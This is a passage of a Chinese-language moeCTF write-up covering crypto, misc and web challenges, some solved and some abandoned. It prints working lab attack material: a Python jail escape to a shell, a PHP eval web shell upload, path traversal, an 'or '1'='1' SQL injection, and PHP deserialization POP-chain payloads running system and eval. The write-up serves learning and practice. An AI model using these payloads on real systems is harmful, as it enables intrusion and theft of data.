    n, e = (53282434320648520638797489235916411774754088938038649364676595382708882567582074768467750091758871986943425295325684397148357683679972957390367050797096129400800737430005406586421368399203345142990796139798355888856700153024507788780229752591276439736039630358687617540130010809829171308760432760545372777123, 4097)
    c = 14615370570055065930014711673507863471799103656443111041437374352195976523098242549568514149286911564703856030770733394303895224311305717058669800588144055600432004216871763513804811217695900972286301248213735105234803253084265599843829792871483051020532819945635641611821829176170902766901550045863639612054
    d0 = 1550452349150409256147460237724995145109078733341405037037945312861833198753379389784394833566301246926188176937280242129
    beta = 0.5
    nbits = n.nbits()
    kbits = d0.nbits()
    print("lower %d bits (of %d bits) is given" % (kbits, nbits))
    p = int(find_p(d0, kbits, e, n))
    print("found p: %d" % p)
    print("not found!")
    q = n//int(p)
    d = inverse(e, (p-1)*(q-1))
    print(long_to_bytes(int(pow(c,d,n))).decode())
```

论文：<https://www.ams.org/notices/199902/boneh.pdf>

## hidden-poly()

```py
from Crypto.Util.Padding import pad
from Crypto.Util.number import *
from Crypto.Cipher import AES
import os

q = 264273181570520944116363476632762225021
key = os.urandom(16)
iv = os.urandom(16)
root = 122536272320154909907460423807891938232
f = sum([a*root**i for i,a in enumerate(key)])
assert key.isascii()
assert f % q == 0

with open('flag.txt','rb') as f:
    flag = f.read()

cipher = AES.new(key,AES.MODE_CBC, iv)
ciphertext = cipher.encrypt(pad(flag,16)).hex()

with open('output.txt','w') as f:
    f.write(f"{iv = }" + "\n")
    f.write(f"{ciphertext = }" + "\n")
iv = b'Gc\xf2\xfd\x94\xdc\xc8\xbb\xf4\x84\xb1\xfd\x96\xcd6\\'
ciphertext = 'd23eac665cdb57a8ae7764bb4497eb2f79729537e596600ded7a068c407e67ea75e6d76eb9e23e21634b84a96424130e'
```

# Misc

## 罗小黑战记

一张`gif`动图，直接用`ToolsFx`的图片模块进行处理，最后扫码

## 杂项入门指北

海报发现摩斯电码`.... ....- ...- . ..--.- .- ..--.- --. ----- ----- -.. ..--.- - .---- -- .`

## ez_Forensics

`cmdscan：可用于查看终端记录`
`vol.py -f flag.raw --profile=Win7SP1x64 cmdscan`

## so many ‘m’

```
a!{ivlotzkEm{CtsvEpbDkwexsotyMuECs!mvlhmenrhwpMh0leydsMbC#CC}sii}tkb}ugCD{zlEeT#kyC0fbukglpopmaekbEthmjcMdsgkvmTnC}eot#dcf{ec@ccgqpfqMycysMuuou!en#{g0cDmoyxTCMgt{joT{jnl0rhoklCe{n0CnxprydeaTg0r{avkEjckjEsxhaohs{Trbkr!ffqip444uwrc}nnevgtCT{jCipogtipzdeDiqsy44rMfj{MzCw#qwg{T4m{cuk!hwuncxdmddeurtsojakrjC#vTDd}0poTT@c!DftjwuDp@mcuheeDtfao!iEcEq}kcf#Mpcam{mml4i4mpDnedamcwtC0nem{mDotnmp4jf@TpxfqMoiqwtdijDfimmCzmxe#gsTu{poeTEhD!u0anvTTTbbi{q}zapcksMifDlovoeac@{0keh0dg{Mi!@tfftqitmuMoMcuTpmcgnmozyrrv#zfmzmetyxxa0wczE}eoD{xcMnoCuebu0otdusiDknfvo0{fEsMftzT!eoslegbypspC4vkxm#uaf@acuemhMyiDou#at0rfl4a}0ixeEktws}pMCfCigaTafg}ffssmwwuTkTuls0{M@c4e@{D{tuorzmyqptChpngkeCohCCMTwqctinc0mcjemclv@cMoqf00poarte@oqmuysm#mo{et4kcCpcgcT}vD}m!g4{E0!Mol0fpo!{srT0pf{cMuCx0bp{ftTmExcrn}0etonez!@C4tfa4aM00siztb@fomfD#{#tMbo@jgb4CM0dEk0tea4aMCafn
```

`many`，直接联想到词频统计
`moectf{C0pMuTaskingD4rE}!vlzbwxyhd#j@q`
调整
`moectf{C0MpuTaskingD4rE}`
这`flag`意思怪怪的

## Abnormal lag

小听一下，豪庭，头尾肯定藏了东西
`Audacity`查看频谱图，横着读
`moectf{09e3f7f8-c970-4c71-92b0-6f03a677421a}`

## ez_F5

`F5`隐写，查看图片属性备注拿到密码
`java Extract suantouwangba.jpg -p no_password`

## moejail_lv1

`help()`能用，但是`!sh`无法进入交互
`base`好像不行，`popen`也用不了，不能进入交互页面，而且`flag`还藏的这么深

```bash
"".__class__.__mro__[-1].__subclasses__()[155].__init__.__globals__['system']('sh')
find / -name "*flag*"
找到
/tmp/.therealflag_7930f4a214d11cc8e1fe3d2691e18ae167f16d8abb646cc880b8ddd79b1de22938e2162129ab7f04cb93c8b77ce0d2eda3ca6ca7dec2ddfdc3bc3bbd6a23a50d  -
通配符匹配出来
cat /tmp/.*
```

## The upside and down

`010`查看16进制，发现是`png`的倒序
厨子导入文件

![](./images/01.webp)

保存扫码

## ctfer2077①()

扫码`Do you want to get the flag?Please enjoy the video:BV1hThreMEyT BV1hThreMEyT`很明显是`B站`的视频，打开，再去下面的视频链接，下载视频
没思路了

## ez_usbpcap()

过滤`usb.src==2.1.1`，导出特定分组
`tshark -r xxx.pcapng -T fields -e usb.capdata | sed '/^\s*$/d' > usbdata.txt`
数据不带冒号

```py
normalKeys = {"04": "a", "05": "b", "06": "c", "07": "d", "08": "e", "09": "f", "0a": "g", "0b": "h", "0c": "i", "0d": "j", "0e": "k", "0f": "l", "10": "m", "11": "n", "12": "o", "13": "p", "14": "q", "15": "r", "16": "s", "17": "t", "18": "u", "19": "v", "1a": "w", "1b": "x", "1c": "y", "1d": "z", "1e": "1", "1f": "2", "20": "3", "21": "4", "22": "5", "23": "6", "24": "7", "25": "8", "26": "9", "27": "0",
              "28": "<RET>", "29": "<ESC>", "2a": "<DEL>", "2b": "t", "2c": "<SPACE>", "2d": "-", "2e": "=", "2f": "[", "30": "]", "31": "\\", "32": "<NON>", "33": ";", "34": "'", "35": "<GA>", "36": ",", "37": ".", "38": "/", "39": "<CAP>", "3a": "<F1>", "3b": "<F2>", "3c": "<F3>", "3d": "<F4>", "3e": "<F5>", "3f": "<F6>", "40": "<F7>", "41": "<F8>", "42": "<F9>", "43": "<F10>", "44": "<F11>", "45": "<F12>"}
shiftKeys = {"04": "A", "05": "B", "06": "C", "07": "D", "08": "E", "09": "F", "0a": "G", "0b": "H", "0c": "I", "0d": "J", "0e": "K", "0f": "L", "10": "M", "11": "N", "12": "O", "13": "P", "14": "Q", "15": "R", "16": "S", "17": "T", "18": "U", "19": "V", "1a": "W", "1b": "X", "1c": "Y", "1d": "Z", "1e": "!", "1f": "@", "20": "#", "21": "$", "22": "%", "23": "^", "24": "&", "25": "*",
             "26": "(", "27": ")", "28": "<RET>", "29": "<ESC>", "2a": "<DEL>", "2b": "t", "2c": "<SPACE>", "2d": "_", "2e": "+", "2f": "{", "30": "}", "31": "|", "32": "<NON>", "33": "\"", "34": ":", "35": "<GA>", "36": "<", "37": ">", "38": "?", "39": "<CAP>", "3a": "<F1>", "3b": "<F2>", "3c": "<F3>", "3d": "<F4>", "3e": "<F5>", "3f": "<F6>", "40": "<F7>", "41": "<F8>", "42": "<F9>", "43": "<F10>", "44": "<F11>", "45": "<F12>"}
nums = []
keys = open("usbdata.txt")
for line in keys:
    if len(line) != 17:
        continue
    nums.append(line[0:2]+line[4:6])
keys.close()
output = ""
for n in nums:
    if n[2:4] == "00":
        continue
    if n[2:4] in normalKeys:
        if n[0:2] == "02":
            output += shiftKeys[n[2:4]]
        else:
            output += normalKeys[n[2:4]]
    else:
        output += '[unknown]'
print('output :\n' + output)
```

好，也是卡住了

## 捂住一只耳

`63 31 43 31 41 52 31 51 71 101`
翻了一下`hint`
对应标准`qwe`键盘坐标，不过这里纵坐标在前，可以根据`101`推断出来
`moectf{nevergetup}`

## readme()

```py
😋 Welcome to the veryveryveryveryveryveryveryvery simple challenge! If your terminal DO NOT support unicode, it may be messed up!
🥳 You got a free hint!
--------------------------------------------------
fd = open("/tmp/therealflag", "r")
the_real_flag = fd.read().strip() # u can't catch me, i am ________
os.system("rm /tmp/therealflag")
def handle(input, print) -> NoReturn:
    pass # not implemented yet
def main():
    pass # not implemented yet
if __name__ == "__main__":
    main()
--------------------------------------------------
```

这里放了个题，还没打，结束了都还没看。。。

## 每人至少300份

我的`imagemagick`出了点问题。。。
拼`3x3`<http://zuohaotu.com/image-merge.aspx>
`gaps run ./flag.png newflag.png --generations=20 --population=200 --size=106`
得到`balabalballablblablbalablbalballbase58lblblblblllblblblblbalblbdjshjshduieyrfdrpieuufghdjhgfjhdsgfsjhdgfhjdsghjgfdshjgfhjdgfhgdh///key{3FgQG9ZFteHzw7W42}??`

```py
def self_encoding(input_text):
    code_setting_first = "doanythingfryuienbcjklmqpsw"
    encoded_text = " "
    for x in input_text:
        if x in code_setting_first:
            if ord(x) < 104:
                num = ord(x) + 19
                x = chr(num)
                encoded_text += x + " "
            elif ord(x) > 115:
                num = ord(x) - 19
                x = chr(num)
                encoded_text += x + " "
            elif 104 <= ord(x) <= 115:
                num = 219 - ord(x)
                x = chr(num)
                encoded_text += x + " "

    number_setting = "0123456789"
    for i in range(len(input_text)):
        if input_text[i] in number_setting:
            if i != len(input_text) - 1:
                x = int(input_text[i]) ^ int(input_text[i+1])
                encoded_text += str(x) + " "
            elif i == len(input_text) - 1:
                encoded_text += input_text[-1]
    return encoded_text

def reverse_encoding(input_text):
    output_text = input_text[::-1]
    return output_text

"main函数看个大概流程奥 uu们"

if __name__ == "__main__":
    input_text = "blblbblblblbbl"
    print(reverse_encoding(self_encoding(input_text)))
```

```py
# encoded.txt
7 3 5 d l i a h i r y
6 5 1 d l i w m l v x h
9 1 31 d l i w i r s a
# decode
firstrow147
secondrow236
thirdrow589
函数逆出来之后，有点小误差，数字可以手动算出来，5是矫正过的
发现其实是二维码的拼接顺序。。。
```

```py
def self_decoding(input_text):
    code_setting_first = "doanythingfryuienbcjklmqpsw"
    decoded_text = " "
    for x in input_text:
        if x in code_setting_first:
            if 115 < ord(x) < 123:
                num = ord(x) - 19
                x = chr(num)
                decoded_text += x
            elif 104 > ord(x) > 96:
                num = ord(x) + 19
                x = chr(num)
                decoded_text += x
            elif 104 <= ord(x) <= 115:
                num = 219 - ord(x)
                x = chr(num)
                decoded_text += x

    return decoded_text
```

尝试发现，是解`3FgQG9ZFteHzw7W42`的`base58`，然后套`flag`头

## the_secret_of_snowball

修改`jpg`文件头为`FF D8`
图片，及文件末尾的隐藏内容解码得到
`moectf{Welc0me_t0_the_secret_life_0f_Misc!}`

## Find It

有两个重点的地方`雄峰集团`，`桔子水晶酒店`，然后就看你用的哪个地图了
一开始找到了，但发现不对，又找了一圈，还是这个答案没错，但人家的念`di`
`moectf{ji_di_bao_you_er_yuan}`

## 我的图层在你之上()

没打

## 解不完的压缩包

找了个脚本

```py
with zipfile.ZipFile('C:\\Users\\27920\\Desktop\\moeCTF\\999.zip', 'r') as myzip:
    myzip.extractall(r'C:\\Users\\27920\\Desktop\\moeCTF')
zip_directory = r'C:\\Users\\27920\\Desktop\\moeCTF'
zip_name = '999.zip'
zipname = zip_directory+zip_name
while True:
    with zipfile.ZipFile(zip_directory+'\\'+zip_name, 'r') as myzips:
        ls = myzips.namelist()
        if '.zip' not in ls[0]:
            print(zip_directory+'\\'+zip_name)
            myzips.extractall(r'C:\\Users\\27920\\Desktop\\moeCTF')
            break
        else:
            myzips.extractall(r'C:\\Users\\27920\\Desktop\\moeCTF')
            zip_name = str(ls[0])
```

得到`cccccccrc.zip`
2字节(看的是原始大小)`CRC爆破`
<https://blog.csdn.net/mochu7777777/article/details/110206427>
或者工具<https://github.com/AabyssZG/CRC32-Tools>
得到密码`*m:#P7j0`，打开即可得到`flag`

## 小小套娃()

没打

# Web

## Web渗透测试与审计入门指北

如见题目要求，用小皮本地启动即可

## 弗拉格之地的入口

爬虫`/robots.txt`，`/webtutorEntry.php`

## 垫刀之路01: MoeCTF？启动！

`cat /flag`失败，提示环境变量`env`

## ez_http

先随便`post`应该`a=1`，不要点击按钮
然后就是基本的`GET POST Referer User-Agent Cookie X-Forwarded-For`

## ProveYourLove

抓一个提交表单的数据包，其他全部放掉
`intruder`模块，选择数字，跑`300`次

```
POST /questionnaire HTTP/1.1
Host: 127.0.0.1:58028
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0
Accept: */*
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Referer: http://127.0.0.1:58028/
Content-Type: application/json
Content-Length: 122
Origin: http://127.0.0.1:58028
Connection: close
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
X-Forwarded-For: 127.0.0.1
Priority: u=4

{"nickname":"HvAng§1§","user_gender":"male","target":"she","target_gender":"female","message":"iloveyou","anonymous":"false"}
```

## 弗拉格之地的挑战

第一步，查看页面源代码

```
<!--恭喜你找到了网页的源代码，通常在这里题目会放一些提示，做题没头绪一定要先进来看一下-->
<!--flag1: bW9lY3Rm-->
<!--下一步：/flag2hh.php-->

第二步，查看响应头，抓包或者开发者工具(F12)
flag2: e0FmdEV
nextpage: /

第三步，get post 修改cookie
flag3: yX3RoMXN

第四步，修改前端代码，id=9
恭喜你！你已经知道，前端的一切都是可以更改的！
flag4: fdFVUMHJ
前往：/flag5sxr.php

第五步，抓包，后端绕过
恭喜，我相信你已经深刻了解了前端不可信任的道理!
flag5: fSV90aDF

第六步，PHP，大小写
flag6: rZV9VX2t

第七步，命令执行，system("cat /flag7");
flag7: rbm93X1dlQn0=
```

## ImageCloud前置

PHP伪协议，`file:///etc/passwd`

## 垫刀之路02: 普通的文件上传

没有任何过滤的文件上传，`a.php`
`<?php eval($_GET['1']);?>`，既然`/flag.sh`读不了，那看看环境变量，`/uploads/a.php?1=system("env");`

## 垫刀之路03: 这是一个图床

只能上传 `jpg/png/gif` 格式的图片哦
上传符合格式的，抓包修改为`.php`
可以上传这样一个`a.jpg`，内容为`<?php phpinfo();?>`
`/uploads/a.php`，`Ctrl f`寻找`moe`

## 垫刀之路04: 一个文件浏览器

目录穿越
`../../../../../../../../../tmp/flag`

## 垫刀之路05: 登陆网站

听说管理员叫 `admin123`，账号有了，先试试万能密码
`admin123' or '1'='1`

## 垫刀之路06: pop base mini moe

```php
<?php

class A {
    // 注意 private 属性的序列化哦
    private $evil;

    // 如何赋值呢
    private $a;

    function __destruct() {
        $s = $this->a;
        $s($this->evil);
    }
}

class B {
    private $b;

    function __invoke($c) {
        $s = $this->b;
        $s($c);
    }
}

 if(isset($_GET['data']))
 {
     $a = unserialize($_GET['data']);
 }
 else {
     highlight_file(__FILE__);
 }
```

一道前置题

```php
<?php
class A
{
    // 注意 private 属性的序列化哦
    public $evil = "cat /flag";

    // 如何赋值呢
    public $a;

    function __destruct()
    {
        $s = $this->a;
        $s($this->evil);
    }
}

class B
{
    public $b = "system";

    function __invoke($c)
    {
        $s = $this->b;
        $s($c);
    }
}

$s = new A();
$s->a = new B();
echo serialize($s);
```

## 垫刀之路07: 泄漏的密码

`url/console`，进入控制台

```bash
>>import os
>>os.popen("ls").read()
>>os.popen("cat flag").read()
```

## 静态网页()

![](./images/02.webp)

访问`final1l1l_challenge.php`

```php
<?php
highlight_file('final1l1l_challenge.php');
error_reporting(0);
include 'flag.php';

$a = $_GET['a'];
$b = $_POST['b'];
if (isset($a) && isset($b)) {
    if (!is_numeric($a) && !is_numeric($b)) {
        if ($a == 0 && md5($a) == $b[$a]) {
            echo $flag;
        } else {
            die('noooooooooooo');
        }
    } else {
        die( 'Notice the param type!');
    }
} else {
    die( 'Where is your param?');
}
```

芜湖，做到这，思路有点卡住了，然后好像去打某某比赛了，后面再补上吧(maybe)

## 电院_Backend()

```php
<?php
error_reporting(0);
session_start();

if($_POST){
    $verify_code = $_POST['verify_code'];

    // 验证验证码
    if (empty($verify_code) || $verify_code !== $_SESSION['captcha_code']) {
        echo json_encode(array('status' => 0,'info' => '验证码错误啦，再输入吧'));
        unset($_SESSION['captcha_code']);
        exit;
    }

    $email = $_POST['email'];
    if(!preg_match("/[a-zA-Z0-9]+@[a-zA-Z0-9]+\\.[a-zA-Z0-9]+/", $email)||preg_match("/or/i", $email)){
        echo json_encode(array('status' => 0,'info' => '不存在邮箱为： '.$email.' 的管理员账号！'));
        unset($_SESSION['captcha_code']);
        exit;
    }

    $pwd = $_POST['pwd'];
    $pwd = md5($pwd);
    $conn = mysqli_connect("localhost","root","123456","xdsec",3306);

    $sql = "SELECT * FROM admin WHERE email='$email' AND pwd='$pwd'";
    $result = mysqli_query($conn,$sql);
    $row = mysqli_fetch_array($result);

    if($row){
        $_SESSION['admin_id'] = $row['id'];
        $_SESSION['admin_email'] = $row['email'];
        echo json_encode(array('status' => 1,'info' => '登陆成功，moectf{testflag}'));
    } else{
        echo json_encode(array('status' => 0,'info' => '管理员邮箱或密码错误'));
        unset($_SESSION['captcha_code']);
    }
}
?>
```

## pop moe

```php
<?php

class class000 {
    private $payl0ad = 0;
    protected $what;

    public function __destruct()
    {
        $this->check();
    }

    public function check()
    {
        if($this->payl0ad === 0)
        {
            die('FAILED TO ATTACK');
        }
        $a = $this->what;
        $a();
    }
}

class class001 {
    public $payl0ad;
    public $a;
    public function __invoke()
    {
        $this->a->payload = $this->payl0ad;
    }
}

class class002 {
    private $sec;
    public function __set($a, $b)
    {
        $this->$b($this->sec);
    }

    public function dangerous($whaattt)
    {
        $whaattt->evvval($this->sec);
    }

}

class class003 {
    public $mystr;
    public function evvval($str)
    {
        eval($str);
    }

    public function __tostring()
    {
        return $this->mystr;
    }
}

if(isset($_GET['data']))
{
    $a = unserialize($_GET['data']);
}
else {
    highlight_file(__FILE__);
}
```

![](./images/03.webp)

```php
<?php

class class000
{
    public $payl0ad = 1;
    public $what;

    public function __destruct()
    {
        $this->check();
    }

    public function check()
    {
        if ($this->payl0ad === 0) {
            die('FAILED TO ATTACK');
        }
        $a = $this->what;
        $a();
    }
}

class class001
{
    public $payl0ad = "dangerous";
    public $a;
    public function __invoke()
    {
        $this->a->payload = $this->payl0ad;
    }
}

class class002
{
    public $sec;
    public function __set($a, $b)
    {
        $this->$b($this->sec);
    }
    public function dangerous($whaattt)
    {
        $whaattt->evvval("1");
    }
}

class class003
{
    public $mystr;
    public function evvval($str)
    {
        eval($str);
    }

    public function __tostring()
    {
        return $this->mystr;
    }
}

$s = new class000();
$s->what = new class001();
$s->what->a = new class002();
$s->what->a->sec = new class003();
$s->what->a->sec->mystr="phpinfo();";
echo serialize($s);
```

有点小卡的地方可能会是，`class003`的`evvval`触发`__tostring`

## 勇闯铜人阵()

```py
import requests
from bs4 import BeautifulSoup
import re

url = 'http://127.0.0.1:50886/'
dict = {"1": "北方",
        "2": "东北方",
        "3": "东方",
        "4": "东南方",
        "5": "南方",
        "6": "西南方",
        "7": "西方",
        "8": "西北方"}
res = requests.post(url, data={"player": "北方", "direct": "弟子明白"})
print(res.text)
for i in range(5):
    soup = BeautifulSoup(res.text, 'html.parser')
    status_element = soup.find(id='status')
    status_text = status_element.get_text() if status_element else ''
    numbers = re.findall(r'\d+', status_text)
    numbers = [int(num) for num in numbers]
    if len(numbers) == 1:
        a = dict[str(numbers[0])]
        res = requests.post(
            url, data={"player": f"{a}", "direct": "弟子明白"})
    else:
        a = dict[str(numbers[0])]
        b = dict[str(numbers[1])]
        res = requests.post(
            url, data={"player": f"{a}一个，{b}一个", "direct": "弟子明白"})
    print(res.text)
    print("="*30)
res = requests.post(url, data={"player": "北方", "direct": "弟子明白"})
print(res.text)
```

脚本不对，没有达到模拟鼠标点击的效果？方向应该没有问题，后面没时间再来看了

## who’s blog?()

卡住，有事，润

## PetStore()

```py
from flask import Flask, request, jsonify, render_template, redirect
import pickle
import base64
import uuid

app = Flask(__name__)

class Pet:
    def __init__(self, name, species) -> None:
        self.name = name
        self.species = species
        self.uuid = uuid.uuid4()

    def __repr__(self) -> str:
        return f"Pet(name={self.name}, species={self.species}, uuid={self.uuid})"

class PetStore:
    def __init__(self) -> None:
        self.pets = []

    def create_pet(self, name, species) -> None:
        pet = Pet(name, species)
        self.pets.append(pet)

    def get_pet(self, pet_uuid) -> Pet | None:
        for pet in self.pets:
            if str(pet.uuid) == pet_uuid:
                return pet
        return None

    def export_pet(self, pet_uuid) -> str | None:
        pet = self.get_pet(pet_uuid)
        if pet is not None:
            self.pets.remove(pet)
            serialized_pet = base64.b64encode(pickle.dumps(pet)).decode("utf-8")
            return serialized_pet
        return None

    def import_pet(self, serialized_pet) -> bool:
        try:
            pet_data = base64.b64decode(serialized_pet)
            pet = pickle.loads(pet_data)
            if isinstance(pet, Pet):
                for i in self.pets:
                    if i.uuid == pet.uuid:
                        return False
                self.pets.append(pet)
                return True
            return False
        except Exception:
            return False

store = PetStore()

@app.route("/", methods=["GET"])
def index():
    pets = store.pets
    return render_template("index.html", pets=pets)

@app.route("/create", methods=["POST"])
def create_pet():
    name = request.form["name"]
    species = request.form["species"]
    store.create_pet(name, species)
    return redirect("/")

@app.route("/get", methods=["POST"])
def get_pet():
    pet_uuid = request.form["uuid"]
    pet = store.get_pet(pet_uuid)
    if pet is not None:
        return jsonify({"name": pet.name, "species": pet.species, "uuid": pet.uuid})
    else:
        return jsonify({"error": "Pet not found"})

@app.route("/export", methods=["POST"])
def export_pet():
    pet_uuid = request.form["uuid"]
    serialized_pet = store.export_pet(pet_uuid)
    if serialized_pet is not None:
        return jsonify({"serialized_pet": serialized_pet})
    else:
        return jsonify({"error": "Pet not found"})

@app.route("/import", methods=["POST"])
def import_pet():
    serialized_pet = request.form["serialized_pet"]
    if store.import_pet(serialized_pet):
        return redirect("/")
    else:
        return jsonify({"error": "Failed to import pet"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8888, debug=False, threaded=True)
```

没打

# 总结

时间有时是集中的，有时是零零碎碎的，所以打起来也是零零碎碎的，战线一拉长就是会出这种问题，因为不是只干这一个比赛
